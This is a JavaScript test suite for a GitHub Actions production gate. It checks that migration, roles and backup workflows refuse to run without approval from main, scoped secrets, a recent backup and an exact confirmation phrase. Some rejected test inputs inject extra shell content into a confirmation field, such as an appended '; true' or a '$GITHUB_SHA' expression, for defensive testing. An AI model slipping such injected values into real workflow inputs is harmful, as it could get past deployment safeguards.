  for (const f of PRODUCTION_WORKFLOWS) assert.deepEqual(runProblems({ ...RUN, GITHUB_WORKFLOW_REF: `o/r/${f}@refs/heads/main` }, HEAD), []);
  for (const [ref, type] of OTHER_REFS) assert.match(runProblems({ ...RUN, GITHUB_REF: ref, GITHUB_REF_TYPE: type }, HEAD).join(), /branch main only/u, ref);
  for (const [change, head, message] of [
    [{ GITHUB_RUN_ATTEMPT: "2" }, HEAD, /re-run/u], [{ GITHUB_RUN_ATTEMPT: undefined }, HEAD, /re-run/u],
    [{ GITHUB_EVENT_NAME: "schedule" }, HEAD, /manual dispatch/u], [{ GITHUB_EVENT_NAME: "push" }, HEAD, /manual dispatch/u], [{ GITHUB_ACTIONS: undefined }, HEAD, /manual dispatch/u],
    [{ GITHUB_WORKFLOW_REF: `o/r/${RETIRED_DATABASE_WORKFLOW}@refs/heads/main` }, HEAD, /reviewed production workflows/u],
    [{ GITHUB_WORKFLOW_REF: `o/r/${DATABASE_WORKFLOW}@refs/heads/feature` }, HEAD, /reviewed production workflows/u],
    [{ GITHUB_WORKFLOW_REF: undefined }, HEAD, /reviewed production workflows/u],
    [{}, "b".repeat(40), /current head of main/u], [{}, null, /could not be read/u], [{ GITHUB_SHA: undefined }, undefined, /could not be read/u]
  ]) assert.match(runProblems({ ...RUN, ...change }, head).join(), message, JSON.stringify(change));
});

test("[PG3] the environment: exists, needs a reviewer, no administrator bypass, main only; anything unreadable is refused", () => {
  assert.deepEqual(environmentProblems(ENV_OK, POLICIES_OK), []);
  for (const missing of [null, undefined, {}, { ...ENV_OK, name: "other" }]) assert.match(environmentProblems(missing, POLICIES_OK).join(), /does not exist or could not be read/u);
  for (const rules of [undefined, [], [{ type: "branch_policy" }], [{ type: "wait_timer", wait_timer: 5 }], [{ type: "required_reviewers", reviewers: [] }], [{ type: "required_reviewers" }]]) {
    assert.match(environmentProblems({ ...ENV_OK, protection_rules: rules }, POLICIES_OK).join(), /no required reviewer/u);
  }
  const team = { type: "Team", reviewer: { slug: "ops", id: 11 } }, listed = reviewers => ({ ...ENV_OK, protection_rules: [{ type: "required_reviewers", reviewers }] });
  assert.match(environmentProblems(listed([team]), POLICIES_OK).join(), /lists no account as required reviewer/u, "who is in a team cannot be read");
  assert.match(environmentProblems(listed([{ type: "User", reviewer: { login: "owner" } }]), POLICIES_OK).join(), /lists no account/u, "no id to compare with");
  assert.deepEqual(environmentProblems(listed([team, ENV_OK.protection_rules[0].reviewers[0]]), POLICIES_OK), []);
  assert.match(environmentProblems({ ...ENV_OK, can_admins_bypass: true }, POLICIES_OK).join(), /administrators can bypass/u);
  assert.match(environmentProblems({ ...ENV_OK, can_admins_bypass: undefined }, POLICIES_OK).join(), /could not be read/u);
  for (const policy of [null, undefined, { protected_branches: true, custom_branch_policies: false }]) assert.match(environmentProblems({ ...ENV_OK, deployment_branch_policy: policy }, POLICIES_OK).join(), /branch main and nothing else/u);
  for (const list of [[], [{ name: "*", type: "branch" }], [{ name: "main", type: "tag" }], [{ name: "main", type: "branch" }, { name: "release/*", type: "branch" }]]) {
    assert.match(environmentProblems(ENV_OK, { total_count: list.length, branch_policies: list }).join(), /branch main and nothing else/u);
  }
  assert.match(environmentProblems(ENV_OK, { total_count: 31, branch_policies: POLICIES_OK.branch_policies }).join(), /nothing else/u, "a further page of policies");
  assert.match(environmentProblems(ENV_OK, null).join(), /nothing else/u);
});

test("[PG4] the approval: an account that the environment lists as reviewer approved this run, and nobody rejected it", () => {
  const check = (reviews, environment = ENV_OK) => approvalProblems(reviews, environment).join();
  assert.equal(check(APPROVED), "");
  const [a] = APPROVED, by = user => [{ ...a, user }], rule = reviewers => ({ ...ENV_OK, protection_rules: [{ type: "required_reviewers", reviewers }] });
  for (const reviews of [null, undefined, {}]) assert.match(check(reviews), /could not be read/u);
  for (const reviews of [[], [{ ...a, environments: [{ name: "staging" }] }], [{ ...a, environments: undefined }]]) assert.match(check(reviews), /records no approval/u);
  for (const reviews of [[{ ...a, state: "rejected" }], [a, { ...a, state: "rejected" }], [{ ...a, state: "pending" }]]) assert.match(check(reviews), /was not approved/u);
  const unlisted = /no approval of this run comes from an account that spatium-production lists/u;
  // Another account, one that took over the owner's old login, a bot with the owner's number, and records without a number.
  for (const user of [{ login: "admin", id: 12, type: "User" }, { login: "owner", id: 12, type: "User" }, { login: "owner", id: 11, type: "Bot" }, { login: "owner", id: "11", type: "User" }, { login: "owner", type: "User" }, null]) assert.match(check(by(user)), unlisted, JSON.stringify(user));
  assert.equal(check(by({ login: "renamed", id: 11, type: "User" })), "", "the number stays when an account is renamed");
  assert.equal(check([...by({ login: "admin", id: 12, type: "User" }), a]), "", "one listed account is enough");
  // The list is missing, empty, or names a team whose number happens to be the account's.
  for (const environment of [null, undefined, {}, rule([]), rule(undefined), rule([{ type: "Team", reviewer: { id: 11 } }]), rule([{ type: "User", reviewer: {} }]), rule([{ type: "User" }])]) assert.match(check(APPROVED, environment ?? null), unlisted, JSON.stringify(environment));
});

test("[PG5] a production secret visible outside the environment is a repository secret: refused, by name only", () => {
  assert.deepEqual(secretScopeProblems("   "), [], "none visible");
  assert.equal(secretScopeProblems("SPATIUM_DATABASE_URL  SPATIUM_BOT_TOKEN").length, 2);
  assert.match(secretScopeProblems(undefined).join(), /was not checked/u, "a gate step without the check");
});

// --- [PG6] the workflows, run -----------------------------------------------------------------------------------

let dir;
before(() => {
  dir = mkdtempSync(path.join(tmpdir(), "gate-"));
  writeFileSync(path.join(dir, "github.mjs"), `import { appendFileSync } from "node:fs";
globalThis.fetch = async url => { const g = JSON.parse(process.env.FAKE_GITHUB), base = "https://api.github.com/repos/o/r/";
  if (!String(url).startsWith(base)) throw new Error("unexpected " + url);
  const p = String(url).slice(base.length); appendFileSync(process.env.LOG, "github " + p + "\\n");
  return p in g && g[p] !== null ? Response.json(g[p]) : new Response("{}", { status: 404 }); };\n`);
  // Only the tools that need a database are replaced. They record their call; every guard script is the real one.
  writeFileSync(path.join(dir, "node"), `#!/bin/sh
case "$*" in
  *admin.js\\ schema-status*) echo "status" >> "$LOG"; exit "$FAKE_STATUS";;
  *admin.js*--plan\\ true*) echo "plan" >> "$LOG"; echo "$FAKE_PLAN";;
  *admin.js\\ migrate*) echo "MIGRATE $*" >> "$LOG";;
  *roles.mjs*) echo "ROLES $2" >> "$LOG"; if [ "$2" = check ]; then exit "$FAKE_ROLES"; fi;;
  *backup:run*) echo "backup" >> "$LOG"; echo x > "$SPATIUM_BACKUP_DESTINATION_DIR/b1"; echo '{"status":"completed","backupId":"b1"}'; exit "$FAKE_BACKUP";;
  *backup:restore-test*) echo "restore" >> "$LOG"; echo '{"result":"passed","backupId":"b1"}';;
  *backup-run-summary*) ;;
  *admin.js*|*full-backup-oneoff*|*c1.mjs*|*encrypt-backup*) echo "TOOL $*" >> "$LOG";;
  *stage-preflight.mjs*${M1}*) echo "preflight $*" >> "$LOG"; exit "$FAKE_PREFLIGHT";;
  *) exec "${process.execPath}" "$@";;
esac\n`);
  for (const f of ["docker", "psql"]) writeFileSync(path.join(dir, f), "#!/bin/sh\nexit 0\n");
  for (const f of ["node", "docker", "psql"]) chmodSync(path.join(dir, f), 0o755);
});
after(() => rmSync(dir, { recursive: true, force: true }));

const DAY = 86_400_000, ago = d => new Date(Date.now() - d * DAY).toISOString();
const BACKUP = { id: 77, path: DIR + "spatium-full-backup.yml", head_branch: "main", event: "workflow_dispatch", status: "completed", conclusion: "success", updated_at: ago(1) };
const ARTIFACT = { name: "spatium-full-backup-77", created_at: ago(1), expired: false, size_in_bytes: 1000 };
const PLAN = ["040_strategy_neutral_evaluations", "041_harden_function_search_path", "042_fundamental_intelligence_foundation", "043_fundamental_surge_context", M1];

/** What a step contains: its name, condition, environment and script. */
function parse(step) {
  const env = {};
  for (const m of (/^ {8}env:\n((?: {10,}.*\n)+)/mu.exec(step)?.[1] ?? "").matchAll(/^ {10}([A-Z_]+): (>-\n(?: {12}.*\n)+|.*\n)/gmu)) env[m[1]] = m[2].replace(/^>-\n/u, "").replace(/\s*\n\s*/gu, " ").trim();
  const block = /^ {8}run: \|\n((?: {10}.*\n|\s*\n)+)/mu.exec(step), line = /^ {8}run: (?!\|)(.+)$/mu.exec(step);
  return { id: /^ {8}id: (\w+)$/mu.exec(step)?.[1], name: /name: (.+)/u.exec(step)?.[1] ?? "", cond: /^ {8}if: (.+)$/mu.exec(step)?.[1], env, run: block ? block[1].replace(/^ {10}/gmu, "") : line?.[1] };
}

/** Runs a workflow as GitHub would, up to the step named `until`. `skipGate`: as if the gate job had been removed. */
function dispatch(file, { run = {}, github = {}, inputs = {}, secrets = {}, repositorySecrets = {}, fake = {}, skipGate = false, ignoreJobIf = false, until = "Schema integrity status" } = {}) {
  const LOG = path.join(dir, "log"); writeFileSync(LOG, "");
  const api = { "git/ref/heads/main": { object: { sha: HEAD } }, [`environments/${ENVIRONMENT}`]: ENV_OK, [`environments/${ENVIRONMENT}/deployment-branch-policies`]: POLICIES_OK,
    "actions/runs/900/approvals": APPROVED, "actions/runs/77": BACKUP, "actions/runs/77/artifacts": { artifacts: [ARTIFACT] }, ...github };
  const all = jobs(FILES[file]), given = [], ran = [];
  const context = { ...RUN, GITHUB_WORKFLOW_REF: `o/r/${file}@${run.GITHUB_REF ?? RUN.GITHUB_REF}`, ...run };
  const base = { PATH: dir + ":" + process.env.PATH, RUNNER_TEMP: dir, LOG, NODE_OPTIONS: "--import=" + path.join(dir, "github.mjs"), FAKE_GITHUB: JSON.stringify(api),
    FAKE_PLAN: JSON.stringify({ plan: PLAN }), FAKE_STATUS: "0", FAKE_PREFLIGHT: "0", FAKE_ROLES: "0", FAKE_BACKUP: "0", GITHUB_ENV: "/dev/null", GITHUB_OUTPUT: "/dev/null", GITHUB_SERVER_URL: "https://github.com", ...fake, ...context };
  const value = (text, visible) => text.replace(/\$\{\{ (.+?) \}\}/gu, (_, e) => {
    const named = /^secrets\.(\w+) != '' && '(\w+)' \|\| ''$/u.exec(e);
    if (named) return (visible[named[1]] ?? "") !== "" ? named[2] : "";
    if (e.startsWith("secrets.")) return visible[e.slice(8)] ?? "";
    if (e.startsWith("inputs.")) return inputs[e.slice(7)] ?? "";
    if (e.startsWith("vars.")) return "https://stand-in.example/";
    return { "github.token": "token", "github.run_id": "900", "runner.temp": dir }[e] ?? "";
  }).replace(/^""$/u, "");
  let output = "";
  const runJob = (id, visible) => {
    const top = Object.fromEntries([...(/^ {4}env:\n((?: {6}.*\n)+)/mu.exec(all[id])?.[1] ?? "").matchAll(/^ {6}([A-Z_]+): (.*)$/gmu)].map(m => [m[1], value(m[2], visible)]));
    let failed = false;
    const outcome = {};
    const holds = t => { // one term of a condition; an unknown one is an error in this test
      let m;
      if (t === "always()") return true;
      if ((m = /^env\.OPERATION (==|!=) '([\w-]+)'$/u.exec(t))) return (top.OPERATION === m[2]) === (m[1] === "==");
      if ((m = /^steps\.(\w+)\.outcome == 'success'$/u.exec(t))) return outcome[m[1]] === "success";
      if (t === "steps.seal.outputs.upload == 'true'") return false;
      throw new Error("condition not understood: " + t);
    };
    for (const s of steps(all[id]).map(parse)) {
      if (s.name.startsWith(until) && !failed) return "until";
      if (s.run === undefined || /npm ci|apt-get/u.test(s.run)) continue;
      if (failed && !(s.cond ?? "").includes("always()")) continue;
      if (s.cond !== undefined && !s.cond.replace(/^\$\{\{|\}\}$/gu, "").split("||").some(c => c.split("&&").every(t => holds(t.trim())))) continue;
      ran.push(s.name);
      const env = Object.fromEntries(Object.entries(s.env).map(([k, v]) => [k, value(v, visible)]));
      if (Object.entries(s.env).some(([k, v]) => v.includes("secrets.") && k !== "REPOSITORY_LEVEL_SECRETS" && env[k] !== "")) given.push(s.name);
      const r = spawnSync("bash", ["-e", "-c", value(s.run, {}).replaceAll("/usr/lib/postgresql/17/bin/psql", "psql")], { encoding: "utf8", timeout: 30_000, env: { ...base, ...top, ...env } });
      output += r.stdout + r.stderr;
      if (s.id !== undefined) outcome[s.id] = r.status === 0 ? "success" : "failure";
      if (r.status !== 0) failed = true;
    }
    return failed ? "failed" : "done";
  };
  const [, main] = Object.keys(all);
  let gate = "skipped", result = "not started";
  if (!skipGate) gate = runJob("gate", repositorySecrets);
  const jobIf = context.GITHUB_REF === "refs/heads/main" && context.GITHUB_RUN_ATTEMPT === "1"; // the condition itself is pinned by [PG1]
  if (gate !== "failed" && (jobIf || ignoreJobIf)) result = runJob(main, { ...repositorySecrets, ...secrets });
  const log = readFileSync(LOG, "utf8").trim().split("\n").filter(Boolean);
  return { gate, result, ran, given, output, log, migrated: log.some(l => l.startsWith("MIGRATE")), tools: log.filter(l => !l.startsWith("github ")) };
}
const SECRETS = { SPATIUM_DATABASE_URL: "postgresql://canary-url", SPATIUM_PRODUCT_DB_PASSWORD: "canary-product", SPATIUM_ENGINE_DB_PASSWORD: "canary-engine", SPATIUM_BACKUP_KEY_PRODUCTION: Buffer.from("canary-key".padEnd(32, "x")).toString("base64"), SPATIUM_BOT_TOKEN: "canary-bot" };
const MIGRATE = { inputs: { operation: "migrate", through: M1, backup_run: "77", confirm: `migrate ${M1} ${HEAD}` }, secrets: SECRETS };
const migrate = extra => dispatch(DATABASE_WORKFLOW, { ...MIGRATE, ...extra });

test("[PG6] migrate, with everything in order: gate, approval, guards, preflight, one bounded migration, postcheck", () => {
  const r = migrate();
  assert.equal(r.migrated, true, r.output);
  assert.equal(r.result, "until");
  assert.match(r.output, /production gate \(entry\): OK[\s\S]*production gate \(approved\): OK[\s\S]*migrate guard: 5 migration\(s\)/u);
  const own = r.log.filter(l => !l.startsWith("github "));
  assert.deepEqual(own.map(l => l.split(" ")[0]), ["status", "plan", "preflight", "MIGRATE", "preflight"]);
  assert.match(own[2], / before --through /u);
  assert.match(own[3], new RegExp(`migrate --to ${M1} --lock-timeout-ms 5000$`, "u"));
  assert.match(own[4], / after --through /u);
  assert.doesNotMatch(r.output, /canary/u, "no secret is printed");
});

test("[PG7] from any ref but main no step gets a credential and no migration runs, whichever single control is left", () => {
  for (const [ref, type] of OTHER_REFS) {
    const run = { GITHUB_REF: ref, GITHUB_REF_TYPE: type };
    for (const file of PRODUCTION_WORKFLOWS) {
      const r = dispatch(file, { run, secrets: SECRETS, inputs: MIGRATE.inputs });
      assert.deepEqual([r.gate, r.result, r.given, r.migrated], ["failed", "not started", [], false], file + " " + ref);
      assert.deepEqual(r.log, ["github git/ref/heads/main"], "nothing else is even looked at");
    }
    // The gate job gone: the job's own condition. That gone too: the approval check. Both gone: the migrate step's guard.
    assert.deepEqual([migrate({ run, skipGate: true })].map(r => [r.result, r.given, r.migrated]), [["not started", [], false]], ref);
    assert.deepEqual([migrate({ run, skipGate: true, ignoreJobIf: true })].map(r => [r.result, r.given, r.migrated]), [["failed", [], false]], ref);
  }
  const guard = steps(jobs(FILES[DATABASE_WORKFLOW]).database).map(parse).find(s => s.name.startsWith("Migration plan and guard"));
  const LOG = path.join(dir, "log");
  for (const [ref] of OTHER_REFS) {
    writeFileSync(LOG, "");
    const r = spawnSync("bash", ["-e", "-c", guard.run], { encoding: "utf8", env: { PATH: dir + ":" + process.env.PATH, LOG, FAKE_STATUS: "0", RUNNER_TEMP: dir, OPERATION: "migrate", THROUGH: M1, BACKUP_RUN: "77", GITHUB_REF: ref } });
    assert.notEqual(r.status, 0, ref);
    assert.match(r.stdout, /migrate runs from main only/u);
  }
});

test("[PG8] approval, environment and credential faults stop a run on main before any step gets a credential", () => {
  const envPath = `environments/${ENVIRONMENT}`, approvals = "actions/runs/900/approvals";
  const atGate = {
    "the environment does not exist": [{ github: { [envPath]: null } }, /does not exist or could not be read/u],
    "no required reviewer": [{ github: { [envPath]: { ...ENV_OK, protection_rules: [] } } }, /no required reviewer/u],
    "administrators may bypass": [{ github: { [envPath]: { ...ENV_OK, can_admins_bypass: true } } }, /administrators can bypass/u],
    "any branch may deploy": [{ github: { [envPath]: { ...ENV_OK, deployment_branch_policy: null } } }, /nothing else/u],
    "branch rules unreadable": [{ github: { [envPath + "/deployment-branch-policies"]: null } }, /nothing else/u],
    "the secret is at repository level": [{ repositorySecrets: { SPATIUM_DATABASE_URL: SECRETS.SPATIUM_DATABASE_URL } }, /SPATIUM_DATABASE_URL exists as a repository secret/u],
    "a re-run": [{ run: { GITHUB_RUN_ATTEMPT: "2" } }, /re-run/u],
    "main has moved on": [{ github: { "git/ref/heads/main": { object: { sha: "b".repeat(40) } } } }, /current head of main/u],
    "GitHub does not answer": [{ github: { "git/ref/heads/main": null } }, /could not be read/u]
  };
  for (const [name, [scenario, message]] of Object.entries(atGate)) {
    const r = migrate(scenario);
    assert.deepEqual([r.gate, r.result, r.given, r.migrated], ["failed", "not started", [], false], name);
    assert.match(r.output, message, name);
    assert.doesNotMatch(r.output, /canary/u, name);
  }
  const atApproval = {
    "started without an approval": [{ github: { [approvals]: [] } }, /records no approval/u],
    "rejected": [{ github: { [approvals]: [{ ...APPROVED[0], state: "rejected" }] } }, /was not approved/u],
    "approved by an account that is not a listed reviewer": [{ github: { [approvals]: [{ ...APPROVED[0], user: { login: "admin", id: 12, type: "User" } }] } }, /comes from an account that/u],
    "approved for another environment": [{ github: { [approvals]: [{ ...APPROVED[0], environments: [{ name: "staging" }] }] } }, /records no approval/u],
    "approvals unreadable": [{ github: { [approvals]: null } }, /could not be read/u],
    "only the failed job is re-run, after its gate passed": [{ skipGate: true, ignoreJobIf: true, run: { GITHUB_RUN_ATTEMPT: "2" } }, /re-run/u]
  };
  for (const [name, [scenario, message]] of Object.entries(atApproval)) {
    const r = migrate(scenario);
    assert.deepEqual([r.result, r.given, r.migrated], ["failed", [], false], name);
    assert.match(r.output, message, name);
    assert.match(r.ran.at(-1), /^This run was approved/u, name + ": nothing runs after it");
    // A backup run has steps that also run after a failure: not after this one.
    const b = migrate({ ...scenario, inputs: { operation: "backup" }, until: "Isolated PostgreSQL 17" });
    assert.deepEqual([b.result, b.given], ["failed", []], name + " (backup)");
    assert.match(b.ran.at(-1), /^This run was approved/u, name + " (backup)");
  }
  const none = migrate({ secrets: {} });
  assert.deepEqual([none.result, none.migrated], ["failed", false]);
  assert.match(none.output, /Missing environment secrets: SPATIUM_DATABASE_URL/u);
});

test("[PG9] backup, order, checksum, schema and stage faults on an approved run stop before the migration", () => {
  const input = x => ({ inputs: { ...MIGRATE.inputs, ...x } }), plan = p => ({ fake: { FAKE_PLAN: JSON.stringify({ plan: p }) } });
  const backup = (x, a = {}) => ({ github: { "actions/runs/77": { ...BACKUP, ...x }, "actions/runs/77/artifacts": { artifacts: [{ ...ARTIFACT, ...a }] } } });
  const cases = {
    "no backup named": [input({ backup_run: "" }), /numeric id/u],
    "the backup run does not exist": [{ github: { "actions/runs/77": null } }, /could not be checked/u],
    "the backup failed": [backup({ conclusion: "failure" }), /did not succeed/u],
    "the backup is too old": [backup({ updated_at: ago(8) }, { created_at: ago(8) }), /older than 7 days/u],
    "the backup file is gone": [backup({}, { expired: true }), /missing or expired/u],
    "no stage chosen": [input({ through: "none" }), /Choose the stage/u],
    "a level that is not a stage": [{ ...input({ through: "042_fundamental_intelligence_foundation", confirm: `migrate 042_fundamental_intelligence_foundation ${HEAD}` }), ...plan(PLAN.slice(0, 3)) }, /not an approved stage/u],
    "a stage is skipped": [{ ...input({ through: "051_product_schema_status", confirm: `migrate 051_product_schema_status ${HEAD}` }), ...plan([...PLAN, "045_x", "046_x", "051_product_schema_status"]) }, /earlier stage is not applied/u],
    "already applied": [plan([]), /already applied/u],
    "the plan goes past the stage": [plan([...PLAN, "045_x"]), /does not end at the requested stage/u],
    "the plan cannot be read": [{ fake: { FAKE_PLAN: "oops" } }, /could not be read/u],
    "checksum drift or an unknown migration": [{ fake: { FAKE_STATUS: "1" } }, /production gate \(approved\): OK/u],
    "the schema differs from the reference": [{ fake: { FAKE_PREFLIGHT: "1" } }, /migrate guard: 5/u]
  };
  for (const [name, [scenario, message]] of Object.entries(cases)) {
    const r = migrate(scenario);
    assert.deepEqual([r.result, r.migrated], ["failed", false], name + "\n" + r.output);
    assert.match(r.output, message, name);
    assert.ok(!r.ran.some(s => s.startsWith("Apply")), name);
  }
});

test("[PG19] migrate needs the exact phrase for this stage and this commit; the plan run prints it, and nothing else about plan changes", () => {
  const right = MIGRATE.inputs.confirm, old = "b".repeat(40), other = "046_derive_baseline_5m_from_scan_bars", form = /must be the phrase that the plan run printed/u;
  const cases = {
    "missing": ["", form],
    "any other text": ["yes", form],
    "the stage alone": [`migrate ${M1}`, form],
    "the commit alone": [`migrate ${HEAD}`, form],
    "wrong stage": [`migrate ${other} ${HEAD}`, /names the stage 046_\w+, but this run is for 044_/u],
    "an earlier level": [`migrate ${PLAN[0]} ${HEAD}`, /names the stage 040_/u],
    "wrong commit, or a phrase from before main moved": [`migrate ${M1} ${old}`, /names another commit/u],
    "wrong stage and commit": [`migrate ${other} ${old}`, /names the stage[\s\S]*names another commit/u],
    "a shortened commit": [`migrate ${M1} ${HEAD.slice(0, 12)}`, form],
    "a branch name": [`migrate ${M1} main`, form],
    "capital letters": [right.toUpperCase(), form],
    "a space at the end": [right + " ", form],
    "a space in front": [" " + right, form],
    "two spaces": [right.replace(" ", "  "), form],
    "another line": [right + "\n" + right, form],
    "more after it": [right + " force", form],
    "in quotes": [`"${right}"`, form],
    "an option": ["--c1", form],
    "a shell expression": ["migrate $THROUGH $GITHUB_SHA", form],
    "the C1 phrase": ["reconcile-c1 xvlahjereqrwamjhnqhc", form],
    "the backup phrase": ["full-backup xvlahjereqrwamjhnqhc", form],
    "a roles phrase": ["roles 0123456789ab", form]
  };
  for (const [name, [confirm, message]] of Object.entries(cases)) {
    const r = migrate({ inputs: { ...MIGRATE.inputs, confirm } });
    assert.deepEqual([r.result, r.migrated], ["failed", false], name + "\n" + r.output);
    assert.match(r.output, message, name);
    assert.ok(!r.ran.some(s => s.startsWith("Apply")), name);
    assert.ok(!r.output.includes(right), "the refusal does not give the answer: " + name);
  }
  // The right phrase replaces none of the other checks.
  assert.match(migrate({ github: { "actions/runs/77": null } }).output, /backup run could not be checked/u);
  // main moved while the run waited: the phrase and the run agree, the approval check still refuses.
  const moved = migrate({ skipGate: true, github: { "git/ref/heads/main": { object: { sha: old } } } });
  assert.deepEqual([moved.result, moved.given, moved.migrated], ["failed", [], false]);

  const plan = extra => dispatch(DATABASE_WORKFLOW, { inputs: { operation: "plan", through: M1 }, secrets: SECRETS, until: "never", ...extra });
  const printed = /while main stays at this commit: (.+)$/mu;
  assert.equal(printed.exec(plan().output)?.[1], right);
  assert.equal(migrate({ inputs: { ...MIGRATE.inputs, confirm: printed.exec(plan().output)[1] } }).migrated, true);
  for (const confirm of ["", "yes", right]) assert.deepEqual([plan({ inputs: { operation: "plan", through: M1, confirm } })].map(r => [r.result, r.migrated]), [["done", false]], "plan ignores confirm");
  assert.doesNotMatch(plan({ fake: { FAKE_PREFLIGHT: "1" } }).output, printed, "no phrase when the preflight refuses");
  assert.doesNotMatch(plan({ fake: { FAKE_PLAN: '{"plan":[]}' } }).output, printed, "no phrase when nothing is left to apply");
  assert.doesNotMatch(plan({ inputs: { operation: "plan", through: "none" } }).output, printed);

  assert.deepEqual(migrateConfirmProblems(right, M1, HEAD), []);
  for (const commit of [undefined, "", "main", HEAD.slice(1), HEAD.toUpperCase()]) assert.match(migrateConfirmProblems(`migrate ${M1} ${commit}`, M1, commit).join(), /commit of this run is unknown/u);
});

test("[PG10] a stage without a schema reference cannot run: the real preflight refuses it", () => {
  for (const stage of ["046_derive_baseline_5m_from_scan_bars", "051_product_schema_status", "052_alert_lifecycle_retention"]) {
    const r = spawnSync(process.execPath, ["scripts/release/stage-preflight.mjs", "before", "--through", stage], { encoding: "utf8", env: { PATH: process.env.PATH } });
    assert.notEqual(r.status, 0);
    assert.match(r.stdout, /no schema check exists for/u);
  }
  const guard = steps(jobs(FILES[DATABASE_WORKFLOW]).database).find(s => s.includes("Migration plan and guard"));
  assert.match(guard, /\n {10}node scripts\/release\/stage-preflight\.mjs before --through "\$THROUGH"\n/u, "for every stage, unconditionally");
});

const OK = "roles " + "a1".repeat(6);
const roles = ({ inputs = {}, ...extra } = {}) => dispatch(DATABASE_WORKFLOW, { inputs: { operation: "roles", confirm: OK, backup_run: "77", ...inputs }, secrets: SECRETS, ...extra });

test("[PG13] roles: read-only plan, then backup, typed code and the plan again before anything is written", () => {
  assert.deepEqual(roles({ inputs: { operation: "roles-check", confirm: "", backup_run: "" } }).tools, ["ROLES check"], "the read-only operation never applies");
  const r = roles();
  assert.deepEqual([r.result, r.tools], ["until", ["ROLES check", "ROLES apply"]], r.output);
  assert.match(r.output, /production gate \(approved\): OK[\s\S]*migrate guard: roles, backup run 77 verified/u);
  assert.doesNotMatch(r.output, /canary/u);

  const backup = (x, a = {}) => ({ github: { "actions/runs/77": { ...BACKUP, ...x }, "actions/runs/77/artifacts": { artifacts: [{ ...ARTIFACT, ...a }] } } });
  const refused = {
    "no code": [{ inputs: { confirm: "" } }, /phrase that roles-check printed/u],
    "the C1 phrase": [{ inputs: { confirm: "reconcile-c1 xvlahjereqrwamjhnqhc" } }, /phrase that roles-check printed/u],
    "a code with an addition": [{ inputs: { confirm: OK + "; true" } }, /phrase that roles-check printed/u],
    "no backup": [{ inputs: { backup_run: "" } }, /numeric id/u],
    "a failed backup": [backup({ conclusion: "failure" }), /did not succeed/u],
    "an old backup": [backup({ updated_at: ago(8) }, { created_at: ago(8) }), /older than 7 days/u],
    "a deleted backup": [backup({}, { expired: true }), /missing or expired/u],
    "a backup from another branch": [backup({ head_branch: "x" }), /not dispatched from main/u],
    "the schema, ledger or an existing role is not as expected": [{ fake: { FAKE_ROLES: "1" } }, /migrate guard: roles/u],
    "not approved": [{ github: { "actions/runs/900/approvals": [] } }, /records no approval/u],
    "another branch, with gate and job condition gone": [{ run: { GITHUB_REF: "refs/heads/feature" }, skipGate: true, ignoreJobIf: true }, /branch main only/u],
    "no password": [{ secrets: { SPATIUM_DATABASE_URL: "x" } }, /Missing environment secrets: SPATIUM_PRODUCT_DB_PASSWORD/u]
  };
  for (const [name, [scenario, message]] of Object.entries(refused)) {
    const x = roles(scenario);
    assert.equal(x.result, "failed", name);
    assert.ok(!x.tools.includes("ROLES apply"), name);
    assert.match(x.output, message, name);
  }
});

test("[PG14] roles.mjs and the two old commands refuse production outside the database workflow, before connecting", () => {
  const url = "postgresql://postgres.xvlahjereqrwamjhnqhc:pw@aws-0-eu-west-1.pooler.supabase.com:5432/postgres";
  const run = (args, env) => spawnSync(process.execPath, args, { encoding: "utf8", timeout: 20_000, env: { PATH: process.env.PATH, DATABASE_URL: url, VIE_DATABASE_SSL_MODE: "verify-full", VIE_DATABASE_SSL_ROOT_CERT_PATH: "deploy/supabase/prod-ca-2021.crt",
    SPATIUM_PRODUCT_DB_USER: "spatium_app", SPATIUM_PRODUCT_DB_PASSWORD: "canary-product-password", SPATIUM_ENGINE_DB_USER: "spatium_engine", SPATIUM_ENGINE_DB_PASSWORD: "canary-engine-password", ...env } });
  const tool = "scripts/release/roles.mjs", apply = [tool, "apply", "--confirm", OK];
  for (const [args, env, message] of [
    [apply, {}, /only from the database workflow/u], [apply, { SPATIUM_ENVIRONMENT: "production" }, /only from the database workflow/u],
    [apply, { DATABASE_URL: url.replace("5432", "6543") }, /transaction pooler/u], [apply, { DATABASE_URL: "postgres://u:p@db.example.com/x" }, /neither a local database/u],
    [apply, { VIE_DATABASE_SSL_MODE: "require" }, /verify-full/u], [apply, { DATABASE_URL: "" }, /not set/u], [[tool, "check"], { DATABASE_URL: "" }, /not set/u],
    [[tool], {}, /usage/u], [[tool, "apply"], {}, /usage/u], [[tool, "apply", OK], {}, /usage/u], [[tool, "check", "--confirm", OK], {}, /usage/u],
    ...["product:login-role", "engine:login-role"].flatMap(c => [[["apps/worker/dist/admin.js", c], {}, /only through the roles operation/u],
      [["apps/worker/dist/admin.js", c], { ...RUN, SPATIUM_ENVIRONMENT: "production" }, /only through the roles operation/u]])
  ]) {
    const r = run(args, env);
    assert.ok(r.status === 1 || r.status === 2, args.join(" ") + r.stdout + r.stderr);
    assert.match(r.stdout + r.stderr, message, args.join(" "));
    assert.doesNotMatch(r.stdout + r.stderr, /canary/u);
  }
});

test("[PG15] with a valid approval every other operation still has the credentials it needs", () => {
  const all = (file, inputs, until = "never") => {
    const r = dispatch(file, { inputs, secrets: SECRETS, until });
    assert.equal(r.result, until === "never" ? "done" : "until", JSON.stringify(inputs) + r.output.slice(-600));
    for (const v of Object.values(SECRETS)) assert.ok(!r.output.includes(v), JSON.stringify(inputs));
    return r;
  };
  for (const operation of ["status", "plan", "c1-check", "backup", "roles-check"]) assert.equal(all(DATABASE_WORKFLOW, { operation, through: "none" }).migrated, false);
  assert.deepEqual(all(DATABASE_WORKFLOW, { operation: "backup" }).tools.slice(0, 3), ["status", "backup", "restore"]);
  assert.ok(all(FULL, { confirm: "full-backup xvlahjereqrwamjhnqhc" }, "Only encrypted files").tools.some(l => l.includes("full-backup-oneoff")));
  assert.equal(all(RIGHTS, { command: "list" }).tools.length, 1);
  const base = { reason: "audit reason", telegram_id: "123456", owner_telegram_id: "123456", confirm_bot: "spatium_bot", release_authorization: "owner, today", drop_pending_updates: "false", arg: "" };
  for (const [command, arg] of [["preflight"], ["status"], ["flags"], ["queue"], ["flag", "a.b_c=on"], ["role", "usr_" + "a".repeat(24) + ":admin:on"], ["bootstrap-owner"], ["user"], ["alert-retention", "24"], ["webhook-set"], ["webhook-remove"]]) {
    assert.ok(all(ADMIN, { ...base, command, arg: arg ?? "" }).tools.length > 0, command);
  }
  // A failure after the approval still cleans up and seals what exists.
